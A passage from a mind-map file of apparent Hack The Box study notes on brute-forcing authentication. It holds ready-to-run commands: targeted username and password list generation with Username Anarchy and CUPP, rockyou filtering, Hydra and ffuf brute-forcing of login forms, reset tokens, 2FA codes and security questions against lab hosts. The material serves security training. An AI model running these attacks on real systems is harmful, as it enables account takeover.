<node TEXT="passwords matching the username" ID="ID_1432181198" CREATED="1798097940545" MODIFIED="1798097941801"/>
</node>
</node>
</node>
</node>
</node>
</node>
<node TEXT="Username Anarchy" ID="ID_1349698963" CREATED="1798178672795" MODIFIED="1798178679624">
<node TEXT="Installation" ID="ID_1281260804" CREATED="1798183209684" MODIFIED="1798183213422">
<node TEXT="starkiller9000000@htb[/htb]$ sudo apt install ruby -y&#xa;starkiller9000000@htb[/htb]$ git clone https://github.com/urbanadventurer/username-anarchy.git&#xa;starkiller9000000@htb[/htb]$ cd username-anarchy" ID="ID_535770993" CREATED="1798183213690" MODIFIED="1798183215177"/>
</node>
<node TEXT="Usage" ID="ID_296088395" CREATED="1798183648405" MODIFIED="1798183650466">
<node TEXT="./username-anarchy Jane Smith &gt; jane_smith_usernames.txt" ID="ID_347655931" CREATED="1798183651823" MODIFIED="1798183652689"/>
</node>
</node>
</node>
<node TEXT="CUPP (Common User Passwords Profiler" ID="ID_1841848932" CREATED="1798183680173" MODIFIED="1798183681552">
<node TEXT="Installation" ID="ID_1394558799" CREATED="1798183749857" MODIFIED="1798183753697">
<node TEXT="sudo apt install cupp -y" ID="ID_1066131403" CREATED="1798183754058" MODIFIED="1798183755177"/>
</node>
<node TEXT="Interactive mode" ID="ID_108060978" CREATED="1798183777367" MODIFIED="1798183781217">
<node TEXT="cupp -i" ID="ID_524377185" CREATED="1798183781376" MODIFIED="1798183782279"/>
</node>
<node TEXT=" filter password list and usage example" ID="ID_1676079976" CREATED="1798209493686" MODIFIED="1798209633006">
<node TEXT="grep -E &apos;^.{6,}$&apos; jane.txt | grep -E &apos;[A-Z]&apos; | grep -E &apos;[a-z]&apos; | grep -E &apos;[0-9]&apos; | grep -E &apos;([!@#$%^&amp;*].*){2,}&apos; &gt; jane-filtered.txt" ID="ID_1002767834" CREATED="1798209508184" MODIFIED="1798209510772"/>
<node TEXT="hydra -L jane_smith_usernames.txt -P jane-filtered.txt IP -s PORT -f http-post-form &quot;/:username=^USER^&amp;password=^PASS^:Invalid credentials&quot;" ID="ID_136462595" CREATED="1798209633999" MODIFIED="1798209634563"/>
</node>
</node>
</node>
<node TEXT="Broken Authentication" POSITION="bottom_or_right" ID="ID_1920811801" CREATED="1798536132822" MODIFIED="1798536133414">
<edge COLOR="#7c7c00"/>
<node TEXT="Brute-Forcing Usernames" ID="ID_702906998" CREATED="1798536145960" MODIFIED="1798536152098">
<node TEXT="ffuf -w /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -u http://154.57.164.70:33083/index.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -d &quot;username=FUZZ&amp;password=invalid&quot; -fr &quot;Unknown user&quot;" ID="ID_1131026429" CREATED="1798536153054" MODIFIED="1798536174906"/>
</node>
<node TEXT="Brute-Forcing Passwords" ID="ID_1592466850" CREATED="1798595951398" MODIFIED="1798595953687">
<node TEXT="starkiller9000000@htb[/htb]$ grep &apos;[[:upper:]]&apos; /opt/useful/seclists/Passwords/Leaked-Databases/rockyou.txt | grep &apos;[[:lower:]]&apos; | grep &apos;[[:digit:]]&apos; | grep -E &apos;.{10}&apos; &gt; custom_wordlist.txt&#xa;&#xa;starkiller9000000@htb[/htb]$ wc -l custom_wordlist.txt" ID="ID_153313540" CREATED="1798595969910" MODIFIED="1798595970949"/>
<node TEXT="awk &apos;length($0) &gt;= 10 &amp;&amp; /[a-z]/ &amp;&amp; /[A-Z]/ &amp;&amp; /[0-9]/&apos; /opt/useful/seclists/Passwords/Leaked-Databases/rockyou.txt &gt; custom_wordlist.txt" ID="ID_1826331665" CREATED="1798595996283" MODIFIED="1798595997181"/>
<node TEXT="ffuf -w ./custom_wordlist.txt -u http://172.17.0.2/index.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -d &quot;username=admin&amp;password=FUZZ&quot; -fr &quot;Invalid username&quot;" ID="ID_1555303195" CREATED="1798596026698" MODIFIED="1798596027408"/>
</node>
<node TEXT="Brute-Forcing Password Reset Tokens" ID="ID_340333654" CREATED="1798597501528" MODIFIED="1798597502537">
<node TEXT="seq -w 0 9999 &gt; tokens.txt" ID="ID_17730723" CREATED="1798598192126" MODIFIED="1798598194005"/>
<node TEXT="ffuf -w ./tokens.txt -u http://weak_reset.htb/reset_password.php?token=FUZZ -fr &quot;The provided token is invalid&quot;" ID="ID_246813830" CREATED="1798598206116" MODIFIED="1798598206925"/>
</node>
<node TEXT="Brute-Forcing 2FA Codes" ID="ID_1557423220" CREATED="1798605339145" MODIFIED="1798605340571">
<node TEXT="starkiller9000000@htb[/htb]$ ffuf -w ./tokens.txt -u http://bf_2fa.htb/2fa.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -b &quot;PHPSESSID=fpfcm5b8dh1ibfa7idg0he7l93&quot; -d &quot;otp=FUZZ&quot; -fr &quot;Invalid 2FA Code&quot;" ID="ID_625249280" CREATED="1798616243426" MODIFIED="1798616244810"/>
</node>
<node TEXT="Vulnerable Password Reset" ID="ID_1567849184" CREATED="1798619227809" MODIFIED="1798619229496">
<node TEXT="Guessable Password Reset Questions" ID="ID_1125067063" CREATED="1798707124692" MODIFIED="1798707125876">
<node TEXT="https://github.com/datasets/world-cities/blob/main/data/world-cities.csv" ID="ID_1574774455" CREATED="1798707134779" MODIFIED="1798707136036"/>
<node TEXT="starkiller9000000@htb[/htb]$ cat world-cities.csv | cut -d &apos;,&apos; -f1 &gt; city_wordlist.txt&#xa;&#xa;starkiller9000000@htb[/htb]$ wc -l city_wordlist.txt" ID="ID_1238966455" CREATED="1798707461108" MODIFIED="1798707461658">
<node TEXT="starkiller9000000@htb[/htb]$ cat world-cities.csv | grep Germany | cut -d &apos;,&apos; -f1 &gt; german_cities.txt&#xa;&#xa;starkiller9000000@htb[/htb]$ wc -l german_cities.txt" ID="ID_796891942" CREATED="1798707513237" MODIFIED="1798707515304"/>
</node>
<node TEXT="ffuf -w ./city_wordlist.txt -u http://pwreset.htb/security_question.php -X POST -H &quot;Content-Type: application/x-www-form-urlencoded&quot; -b &quot;PHPSESSID=39b54j201u3rhu4tab1pvdb4pv&quot; -d &quot;security_response=FUZZ&quot; -fr &quot;Incorrect response.&quot;" ID="ID_1096430279" CREATED="1798707478514" MODIFIED="1798707480182"/>
</node>
</node>
</node>
</node>
</map>
